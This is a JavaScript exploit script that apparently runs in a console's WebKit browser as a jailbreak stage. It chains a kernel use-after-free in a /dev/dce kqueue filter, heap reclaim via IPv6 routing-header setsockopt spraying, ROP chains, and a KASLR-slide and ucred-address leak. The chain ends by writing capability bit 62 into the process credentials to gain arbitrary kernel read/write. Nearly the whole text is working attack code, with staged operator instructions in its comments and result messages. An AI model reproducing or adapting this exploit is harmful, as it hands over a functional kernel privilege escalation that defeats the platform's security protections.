// CAP-62 FLIP — integrated F7-in-WebKit chain (build on dce_f7fire.js's proven magazine-POP reclaim).
// The dce dangling-knlist UAF + RTHDR 256-zone reclaim + SMAP-off userland arming + CFI-valid write gadget
// (slot 0x804699e0 -> 0x806377a0, `*(*(rdi)+0x10) = *(*(rdi+0x18)+0x88)`) are UNCHANGED from dce_f7fire.js
// (do not retune the child ROP — it is the proven reclaim). Only the `arm` buffer and the verify calls differ.
//
// GOAL: set ucred+0x60 bit 62 (cap-62, the master gate; sub_80811680). Once set, sc573 gives arbitrary R/W.
// The write gadget is a plain 8-byte STORE (no OR gadget targets kernel memory — scanned), so cap-62 is a
// read-modify-write across runs: MODE_READ learns the full cap word, MODE_WRITE stores (capword | bit62),
// preserving every other cap bit. Both fires are PURE-CONSTANT arms once UCRED_VA is known.
//
// UCRED_VA = our WebKit proc's ucred kernel VA (per-boot constant; our proc persists across payload runs).
// It is obtained separately (so = F12-leaked PF_ROUTE socket VA; ucred = *(so+0x318)); see
// 14.22/finding-ucred-va-leak.md. Until it is known this probe runs MODE_SELFTEST (benign MARKER write to a
// userland slot, == dce_f7fire.js) so the reclaim is still exercised/validated. sc587 (get_authinfo) reads
// caps&0x7000 before and after the fire = the cap-62 transition oracle (buf[1] bit62 = 0x4000...).
//
// PER-BOOT CONSTANTS (update every boot; SLIDE is F12-verified and refuses on mismatch). Fill them in order
// as each run's beacon reveals the next — a 4-step chain, each value a per-boot constant:
//   1. MODE_SELFTEST (all 0): validates reclaim + leaks `so` (our PF_ROUTE socket VA). Copy `so=` -> SO_VA.
//   2. MODE_LEAK_UCRED (SO_VA set): fire reads *(so+0x318)=ucred -> udst. Copy `udst=` -> UCRED_VA.
//   3. MODE_READ (UCRED_VA set): fire reads *(ucred+0x60)=cap word -> udst. Copy `udst=` -> CAPWORD.
//   4. MODE_WRITE (UCRED_VA+CAPWORD set): fire stores (CAPWORD|bit62) -> ucred+0x60. sc587 confirms cap-62.
// `so` stays valid across runs because the leaked PF_ROUTE fd is never closed (persists in our proc's fd table).
const SLIDE     = 0x1dc90000n;        // KASLR slide THIS boot (F12-verified 2026-12-06, base 0xffffffff9dea0000, aligned, RETADDR RVA 0xaf8650 confirms shift~0). UPDATE on reboot.
const SO_VA     = 0x0n;               // our PF_ROUTE socket kernel VA (from step-1 `so=`). ucred = *(SO_VA+0x318).
const UCRED_VA  = 0x0n;               // our ucred kernel VA (from step-2 `udst=`).
const CAPWORD   = 0x0n;               // full *(ucred+0x60) (from step-3 `udst=`).
const MODE_SELFTEST   = (SO_VA === 0n && UCRED_VA === 0n);
const MODE_LEAK_UCRED = (SO_VA !== 0n && UCRED_VA === 0n);
const MODE_READ       = (UCRED_VA !== 0n && CAPWORD === 0n);
const MODE_WRITE      = (UCRED_VA !== 0n && CAPWORD !== 0n);

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_CLOSE = 0x6, SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_SETSOCKOPT = 0x69;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const SYS_THR_NEW = 0x1c7, SYS_THR_EXIT = 0x1af, SYS_CPUSET_SETAFFINITY = 0x1e8, SYS_GET_AUTHINFO = 0x24b;
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40, RTM_HDR = 0x98, SO_USELOOPBACK = 0x40, MSG_DONTWAIT = 0x80;
const AF_INET6_ = 28, SOCK_DGRAM_ = 2, LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, SEL = 6;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10, MAIN_CORE = 4, CHILD_CORE = 5;
const N_KEYS = 24, N_SOCK = 48, N_FILL = 7, CHILD_DONE = 0xd0c3;
// multi-O: free N_ITER distinct dce softcs (head-first), racing an attach-burst into each one's
// close-window. Attach always targets the pid's head O (sub_808A1400: match on O->pid only), and the
// dtor drops ALL the proc's -13 knotes before unlink — so one close = one dangling-knote lottery on the
// head O. Closing head-first N_ITER times gives N_ITER independent lotteries + a deeper 256-freelist for
// the DRAW reclaim. CYCLE_NS spaces child closes and main bursts; preburst aligns cycle 0.
// N_ITER=1 ONLY: the dce F7 bug yields exactly one usable dangling knote per race. The dtor's knote-drop
// kqflxwt2(proc,-13,pid,0) matches on filter+pid and is O-independent, so any 2nd close sweeps the 1st
// close's dangle before reclaim/delete -> multi-O (N_ITER>1) self-cannibalizes to 0 survivors (proven on
// console 2026-12-06). Keep this at 1; raise reclaim odds another way or bank. The N_ITER loop machinery
// is retained only so a future per-O sequential (close->reclaim->fire) rework is a small diff.
const N_ITER = 1;
const WRITE_STUB = 0xffffffff804699e0n + SLIDE;   // CFI-valid jump-thunk -> write gadget 0x806377a0
const MARKER = 0x00212144454e5750n;               // "PWNED!!\0" (selftest only)
const GUARD_UNSLID = 0xffffffff83b5c310n;         // &__stack_chk_guard (F12 anchor)
const CAP62 = 0x4000000000000000n;

const PIN = 104, SETUP_ENT = 248, SS_ENT = 104;
const CLOSE_ENT = 96;  // pop_rax;CLOSE pop_rdi;<fd imm, main-patched> syscall  +  nanosleep(ts_cycle): pop_rax pop_rdi pop_rsi syscall

// --- auto-sweep of CYCLE_NS (per-close cadence) across runs, persisted so "just run it a bunch" walks the
// table. preburst is pinned (160k, best single-O straddle band); the new unknown is the spacing that keeps
// each main burst aligned to its head-first close. Each value tried SWEEP_REPEAT times, then advances; wraps.
const CYCLE_SWEEP = [10000n, 20000n, 30000n, 45000n, 60000n, 90000n, 130000n, 180000n, 260000n, 400000n];
const SWEEP_REPEAT = 5;
const SWEEP_KEY = 'cap62_cyc';
function sweepGetN() {
  try { const v = localStorage.getItem(SWEEP_KEY); if (v !== null) return parseInt(v, 10) || 0; } catch (e) {}
  try { const m = (document.cookie || '').match(/(?:^|;\s*)cap62_cyc=(\d+)/); if (m) return parseInt(m[1], 10) || 0; } catch (e) {}
  return 0;
}
function sweepSetN(n) {
  try { localStorage.setItem(SWEEP_KEY, String(n)); return; } catch (e) {}
  try { document.cookie = 'cap62_cyc=' + n + ';path=/;max-age=86400'; } catch (e) {}
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // ---- fire arm buffer (kl_lockarg = arm; SMAP off; gadget: rcx=*(arm+0x18); rax=*(arm); rcx=*(rcx+0x88); *(rax+0x10)=rcx) ----
  const arm = malloc(0x98);
  for (let i = 0; i < 0x98; i += 8) write64(arm + i, 0n);
  const udst = malloc(16); write64(udst, 0n); write64(udst + 8, 0n);   // READ/SELFTEST landing slot (in backing)
  const wval = malloc(8);  write64(wval, 0n);                          // WRITE value holder
  let armNote;
  if (MODE_WRITE) {
    // store (CAPWORD|CAP62) into ucred+0x60: rax=*(arm)=UCRED+0x50 -> *(rax+0x10)=ucred+0x60;
    // value = *(*(arm+0x18)+0x88) ; put value in wval, point arm+0x18 at wval-0x88.
    write64(wval, CAPWORD | CAP62);
    write64(arm + 0x00, UCRED_VA + 0x50n);
    write64(arm + 0x18, BigInt(wval) - 0x88n);
    armNote = `WRITE ucred+0x60 <- 0x${(CAPWORD | CAP62).toString(16)}`;
  } else if (MODE_READ) {
    // leak the cap word: value = *(*(arm+0x18)+0x88) = *(UCRED+0x60) ; store to udst (rax=*(arm)=udst-0x10)
    write64(arm + 0x00, BigInt(udst) - 0x10n);
    write64(arm + 0x18, UCRED_VA + 0x60n - 0x88n);
    armNote = `READ *(ucred+0x60) -> udst`;
  } else if (MODE_LEAK_UCRED) {
    // leak our ucred VA: value = *(*(arm+0x18)+0x88) = *(SO_VA+0x290+0x88) = *(so+0x318) = so_cred ; -> udst
    write64(arm + 0x00, BigInt(udst) - 0x10n);
    write64(arm + 0x18, SO_VA + 0x290n);     // +0x290+0x88 = +0x318 = so_cred
    armNote = `LEAK ucred = *(so+0x318) -> udst`;
  } else {
    // SELFTEST: benign *(udst)=MARKER (validates reclaim+fire with no kernel target), == dce_f7fire.js
    write64(arm + 0x00, BigInt(udst) - 0x10n);
    write64(arm + 0x18, BigInt(arm));
    write64(arm + 0x88, MARKER);
    armNote = `SELFTEST *(udst)=MARKER (UCRED_VA unknown — set it from finding-ucred-va-leak.md)`;
  }

  // forged knlist reclaim body (152B -> 256 zone): kl_lock/unlock = write-stub, kl_lockarg = arm
  const sbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(sbuf + i, 0n);
  write8(sbuf + 1, 0x12); write8(sbuf + 3, 9);     // ip6r_len=0x12, segleft=9 (=len/2, REQUIRED else EINVAL)
  write64(sbuf + 0x30, 0n);                         // SLIST head
  write64(sbuf + 0x38, WRITE_STUB);                 // kl_lock
  write64(sbuf + 0x40, WRITE_STUB);                 // kl_unlock (CFI-valid; idempotent)
  write64(sbuf + 0x58, BigInt(arm));                // kl_lockarg = rdi
  write32(sbuf + 0x60, 0);                          // autodestroy

  // kevent templates. ADDS stay PER-KEY (kadd[c][k]) and are issued as N_KEYS separate syscalls spread over
  // time — the straddle: one of them lands in the µs-wide post-drop/pre-unlink window and dangles. (A single
  // atomic nchanges=N_KEYS batch is one instant and never lands inside the window -> 0 survivors.) DELETES are
  // batched per cycle (kdelBlk[c], contiguous block) — they need not straddle, just fire whatever dangled, so
  // one kevent/cycle (with eventlist so missing idents don't abort) keeps the chain under ROP_LIMIT.
  const KB = N_KEYS * 0x20;
  const kadd = [], kdelBlk = [];
  for (let c = 0; c < N_ITER; c++) {
    const ac = [];
    const db = malloc(KB); for (let i = 0; i < KB; i += 8) write64(db + i, 0n);
    for (let k = 0; k < N_KEYS; k++) {
      const ident = (BigInt(SEL) << 48n) | BigInt(c * N_KEYS + k + 1);
      const a = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(a + i, 0n);
      write64(a + 0x00, ident); write16(a + 0x08, DCE_FILTER); write16(a + 0x0a, EV_ADD);
      write64(db + k * 0x20, ident); write16(db + k * 0x20 + 0x08, DCE_FILTER); write16(db + k * 0x20 + 0x0a, EV_DELETE);
      ac.push(a);
    }
    kadd.push(ac); kdelBlk.push(db);
  }
  const evl = malloc(KB); for (let i = 0; i < KB; i += 8) write64(evl + i, 0n);   // shared eventlist (errors)

  // RTM_GET leak message (slide verify + so leak)
  const d0 = RTM_HDR, g = d0 + 0x10, au = g + 0x100, msglen = au + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, 0x13371337);
  write8(msg + d0, 0x10); write8(msg + d0 + 1, 2); write32(msg + d0 + 4, 0x0100007f);
  write8(msg + g, 0xff); write8(msg + au, 0xff); write8(msg + au + 1, 28);
  const reply = malloc(0x800);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts, 0n); write64(ts + 8, 2000000n);
  const tsw = malloc(0x10); write64(tsw, 0n); write64(tsw + 8, 60000000n);
  const ts0 = malloc(0x10); write64(ts0, 0n); write64(ts0 + 8, 0n);   // kevent timeout {0,0}: apply changes, report errors, return now (no wait-phase block)
  // ts_cycle: child per-close spacing. The sweep walks this (CYCLE sweep) to align main bursts to the
  // head-first close cadence. Main's per-cycle trailing sleep uses the same buffer.
  const ts_cycle = malloc(0x10); write64(ts_cycle, 0n);
  // preburst fixed to the best single-O straddle band from the prior sweep; now sweep CYCLE_NS instead,
  // since the per-cycle cadence (close-window spacing) is the new unknown for multi-O alignment.
  const preburst = 160000n;
  const sweepN = sweepGetN();
  const sweepIdx = Math.floor(sweepN / SWEEP_REPEAT) % CYCLE_SWEEP.length;
  const cycle = CYCLE_SWEEP[sweepIdx];
  sweepSetN(sweepN + 1);
  write64(ts_cycle + 8, cycle);
  const tspb = malloc(0x10); write64(tspb, 0n); write64(tspb + 8, preburst);

  // sc587 get_authinfo buffers (pre- and post-fire). buf[1] = caps & 0x7000... ; bit62 = 0x4000...
  const authPre = malloc(136); for (let i = 0; i < 136; i += 8) write64(authPre + i, 0n);
  const authPost = malloc(136); for (let i = 0; i < 136; i += 8) write64(authPost + i, 0n);

  // ---- child ROP buffers (reclaim; UNCHANGED from dce_f7fire.js) ----
  const child_rop = malloc(0xc800), child_stack = malloc(0x100), child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0n);
  const cmark = malloc(8); write64(cmark, 0n);
  const child_mask = malloc(CPUSET_SIZE); write64(child_mask, 0n); write64(child_mask + 8, 0n);
  write8(child_mask + (CHILD_CORE >> 3), 1 << (CHILD_CORE & 7));
  const main_mask = malloc(CPUSET_SIZE); write64(main_mask, 0n); write64(main_mask + 8, 0n);
  write8(main_mask + (MAIN_CORE >> 3), 1 << (MAIN_CORE & 7));
  const thr_param = malloc(0x68); for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0n);
  const scratch8 = malloc(8); write64(scratch8, 0n);

  const baseSETUP = child_rop + PIN;
  const baseClose = baseSETUP + N_SOCK * SETUP_ENT;
  const baseFILL = baseClose + N_ITER * CLOSE_ENT;
  const baseDRAW = baseFILL + N_FILL * SS_ENT;
  const rdiOff = 3 * 8;
  const setupRdiOff = 21 * 8;

  let p = child_rop; const emit = (v) => { write64(p, v); p += 8; };
  const close_fd_slot = [];   // addr of each close-entry's fd immediate; MAIN's opens store_abs into these

  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY); emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID); emit(t.pop_rdx); emit(-1); emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask); emit(t.syscall_wrapper);
  if (p !== baseSETUP) throw new Error('STAGE_STOP LAYOUT_PIN|' + (p - child_rop));

  for (let i = 0; i < N_SOCK; i++) {
    const eStart = p;
    const fillSlot = (i < N_FILL) ? (baseFILL + i * SS_ENT + rdiOff) : scratch8;
    const drawSlot = baseDRAW + i * SS_ENT + rdiOff;
    const setupRdi = eStart + setupRdiOff;
    emit(t.pop_rax); emit(SYS_SOCKET); emit(t.pop_rdi); emit(AF_INET6_); emit(t.pop_rsi); emit(SOCK_DGRAM_); emit(t.pop_rdx); emit(0); emit(t.syscall_wrapper);
    emit(t.pop_rdi); emit(fillSlot); emit(t.store_rax);
    emit(t.pop_rdi); emit(drawSlot); emit(t.store_rax);
    emit(t.pop_rdi); emit(setupRdi); emit(t.store_rax);
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(sbuf); emit(t.pop_r8); emit(152); emit(t.syscall_wrapper);
    if (p !== eStart + SETUP_ENT) throw new Error('STAGE_STOP LAYOUT_SETUP|' + i + '|' + (p - eStart));
  }
  if (p !== baseClose) throw new Error('STAGE_STOP LAYOUT_CLOSE|' + (p - child_rop));

  // N_ITER closes, head-first, each trailed by nanosleep(ts_cycle) so the matching main burst straddles it.
  // fd immediate is patched at runtime by MAIN's N_ITER opens (store_abs -> close_fd_slot).
  for (let j = 0; j < N_ITER; j++) {
    const eStart = p;
    emit(t.pop_rax); emit(SYS_CLOSE); emit(t.pop_rdi); close_fd_slot.push(p); emit(0); emit(t.syscall_wrapper);
    emit(t.pop_rax); emit(SYS_NANOSLEEP); emit(t.pop_rdi); emit(ts_cycle); emit(t.pop_rsi); emit(0); emit(t.syscall_wrapper);
    if (p !== eStart + CLOSE_ENT) throw new Error('STAGE_STOP LAYOUT_CLOSEENT|' + j + '|' + (p - eStart));
  }
  if (p !== baseFILL) throw new Error('STAGE_STOP LAYOUT_FILL|' + (p - child_rop));

  for (let i = 0; i < N_FILL; i++) {
    const eStart = p;
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(0); emit(t.pop_r8); emit(0); emit(t.syscall_wrapper);
    if (p !== eStart + SS_ENT) throw new Error('STAGE_STOP LAYOUT_FILLENT|' + i);
  }
  if (p !== baseDRAW) throw new Error('STAGE_STOP LAYOUT_DRAW|' + (p - child_rop));

  for (let i = 0; i < N_SOCK; i++) {
    const eStart = p;
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(sbuf); emit(t.pop_r8); emit(152); emit(t.syscall_wrapper);
    if (p !== eStart + SS_ENT) throw new Error('STAGE_STOP LAYOUT_DRAWENT|' + i);
  }

  emit(t.pop_rdi); emit(cmark); emit(t.pop_rax); emit(CHILD_DONE); emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT); emit(t.pop_rdi); emit(0); emit(t.syscall_wrapper);
  if (p - child_rop > 0xc800) throw new Error('STAGE_STOP CHILD_ROP_OVERFLOW|' + (p - child_rop));

  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp); write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0); write64(thr_param + 0x20, child_tls); write64(thr_param + 0x28, 0x100);

  // ---- main call sequence ----
  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  const fsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const fopt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const fwr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const fnap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const frd = poc_syscall(SYS_RECVFROM, [0, reply, 0x800, MSG_DONTWAIT, 0, 0]);
  fsock.forward = [{ to: fopt, arg: 0 }, { to: fwr, arg: 0 }, { to: frd, arg: 0 }];
  re(fsock); re(fopt); re(fwr); re(fnap); const s_frd = re(frd);

  const s_authPre = re(poc_syscall(SYS_GET_AUTHINFO, [0, authPre]));   // caps BEFORE the fire

  re(poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]));

  // MAIN opens N_ITER /dev/dce fds -> N_ITER distinct cdevpriv softcs (all our pid), BEFORE spawning the
  // child, so the O's exist deterministically pre-race (matches the proven single-O timing). open i patches
  // child close-entry (N_ITER-1-i) so the child closes head-first (last-opened = head the attach resolves to).
  const sOpen = [];
  for (let i = 0; i < N_ITER; i++) {
    const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]); op.store_abs = [close_fd_slot[N_ITER - 1 - i]];
    sOpen.push(re(op));
  }
  const kq = poc_syscall(SYS_KQUEUE, []);
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  const s_kq = re(kq); const s_spawn = re(spawn);

  re(poc_syscall(SYS_NANOSLEEP, [tspb, 0]));   // align burst 0 to the child's first (head) close window

  const kqfwd = [];
  // SEQUENTIAL per-key adds (nchanges=1, nevents=0, NULL timeout — proven straddle; no wait-phase block).
  for (let c = 0; c < N_ITER; c++) {
    for (let k = 0; k < N_KEYS; k++) { const cc = poc_syscall(SYS_KEVENT, [0, kadd[c][k], 1, 0, 0, 0]); kqfwd.push({ to: cc, arg: 0 }); re(cc); }
    re(poc_syscall(SYS_NANOSLEEP, [ts_cycle, 0]));   // advance with the child's close cadence -> next head
  }

  re(poc_syscall(SYS_NANOSLEEP, [tsw, 0]));   // wait for child FILL/DRAW to reclaim the N_ITER freed O slots

  // BATCHED deletes, one kevent/cycle (nchanges=N_KEYS, eventlist, {0,0} timeout): fire whatever dangled.
  const delRet = [];
  for (let c = 0; c < N_ITER; c++) {
    const cc = poc_syscall(SYS_KEVENT, [0, kdelBlk[c], N_KEYS, evl, N_KEYS, ts0]); kqfwd.push({ to: cc, arg: 0 });
    delRet.push(re(cc));
  }
  kq.forward = kqfwd;

  const s_authPost = re(poc_syscall(SYS_GET_AUTHINFO, [0, authPost]));  // caps AFTER the fire

  st = {
    backing, cmark_off: cmark - backing, reply_off: reply - backing, udst_off: udst - backing,
    authPre_off: authPre - backing, authPost_off: authPost - backing,
    frd: s_frd, kq: s_kq, spawn: s_spawn, sOpen, delRet,
    authPre: s_authPre, authPost: s_authPost, child_bytes: p - child_rop, armNote,
    sweepIdx, preburst, cycle, sweepN,
  };
  return seq;
}

function poc_main() {
  if (!st) { beacon('CAP62', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };
  const cmk = stage_view.getUint32(st.cmark_off, true) >>> 0;

  // slide verify from F12 (author+0xa8 = saved r15 = &__stack_chk_guard + slide)
  const b = new Uint8Array(0x800);
  for (let i = 0; i < 0x800; i++) b[i] = stage_view.getUint8(st.reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < 0x800; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  let slideOK = '?', stale = false, soLeak = 0n;
  if (author >= 0) {
    let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(b[author + 0xa8 + k] | 0);
    const leaked = r15 - GUARD_UNSLID;
    stale = leaked !== SLIDE;
    slideOK = stale ? `MISMATCH leaked=0x${leaked.toString(16)} -> DO NOT TRUST` : `OK(0x${SLIDE.toString(16)})`;
    for (let k = 7; k >= 0; k--) soLeak = (soLeak << 8n) | BigInt(b[author + 0x98 + k] | 0);  // socket* (so); ucred=*(so+0x318)
  }

  // batched delete: per-cycle return = # eventlist entries = # EV_DELETEs that errored (ENOENT). survivors = N_KEYS - that.
  const delR = st.delRet.map((s) => slot(s)).join(',');
  const capPre = q(st.authPre_off + 8), capPost = q(st.authPost_off + 8);     // buf[1] = caps & 0x7000...
  const udv = q(st.udst_off);

  const modeName = MODE_WRITE ? 'WRITE' : MODE_READ ? 'READ' : MODE_LEAK_UCRED ? 'LEAK_UCRED' : 'SELFTEST';
  beacon('CAP62', `mode=${modeName} arm="${st.armNote}" slide=${slideOK} so=0x${soLeak.toString(16)} (ucred=*(so+0x318))`);
  flush_beacons();
  beacon('CAP62', `sweep=idx${st.sweepIdx} cycle=${st.cycle} preburst=${st.preburst} n=${st.sweepN} N_ITER=${N_ITER} | kq=${slot(st.kq)} thr_new=${slot(st.spawn)} child_done=${cmk === CHILD_DONE ? 1 : 0} fds=[${st.sOpen.map((s) => slot(s)).join(',')}] delRet=[${delR}] survivors=[${st.delRet.map((s) => N_KEYS - slot(s)).join(',')}] child_bytes=0x${st.child_bytes.toString(16)}`);
  flush_beacons();
  beacon('CAP62', `authPre(sc587 ret=${slot(st.authPre)}) caps&0x7000=0x${capPre.toString(16)} | authPost(ret=${slot(st.authPost)}) caps&0x7000=0x${capPost.toString(16)} | udst=0x${udv.toString(16)}`);
  flush_beacons();

  let v;
  if (stale) {
    v = 'SLIDE stale (reboot?) — WRITE_STUB invalid; did NOT trust. Re-leak SLIDE and update.';
  } else if (MODE_SELFTEST) {
    v = (udv === MARKER)
      ? `SELFTEST WRITE CONFIRMED (reclaim+fire work). STEP 2: set SO_VA=0x${soLeak.toString(16)}n and re-run (MODE_LEAK_UCRED). Keep this boot — so stays valid (fd not closed).`
      : `SELFTEST: udst!=MARKER (reclaim missed this run; delRet=[${delR}]). RE-RUN — ~1/3 per primed draw. No crash = safe. (so=0x${soLeak.toString(16)} is still valid to bake into SO_VA once a run lands.)`;
  } else if (MODE_LEAK_UCRED) {
    v = (udv !== 0n && udv !== MARKER)
      ? `UCRED_VA LEAKED = 0x${udv.toString(16)}. STEP 3: set UCRED_VA=0x${udv.toString(16)}n and re-run (MODE_READ) to leak the cap word. (plausibility: should be a DMAP ptr 0xffff...)`
      : `LEAK_UCRED: udst not populated (reclaim missed; delRet=[${delR}]) — RE-RUN. If it NEVER populates, SO_VA may be stale (socket freed) — re-leak so via a fresh SELFTEST run. No crash = safe.`;
  } else if (MODE_READ) {
    v = (udv !== 0n && udv !== MARKER)
      ? `READ got cap word = 0x${udv.toString(16)}. STEP 4: set CAPWORD=0x${udv.toString(16)}n and re-run (MODE_WRITE) to set bit62. (sanity: udv&0x7000...=0x${(udv & 0x7000000000000000n).toString(16)} should equal capPre&0x7000=0x${capPre.toString(16)}.)`
      : `READ: udst not populated (reclaim missed; delRet=[${delR}]) — RE-RUN. No crash = safe.`;
  } else { // MODE_WRITE
    const got = (capPost & CAP62) !== 0n;
    v = got
      ? `*** CAP-62 SET *** caps&0x7000: 0x${capPre.toString(16)} -> 0x${capPost.toString(16)} (bit62 now 1). Master gate open — pivot to sc573 internal_workbench for arbitrary kernel R/W. JAILBREAK FOOTHOLD.`
      : `WRITE fired but cap-62 not yet set (pre=0x${capPre.toString(16)} post=0x${capPost.toString(16)}, delRet=[${delR}]). Reclaim missed this run — RE-RUN (write is idempotent; persists once set). No crash = safe.`;
  }
  beacon('CAP62', `VERDICT ${v}`);
  flush_beacons();
}
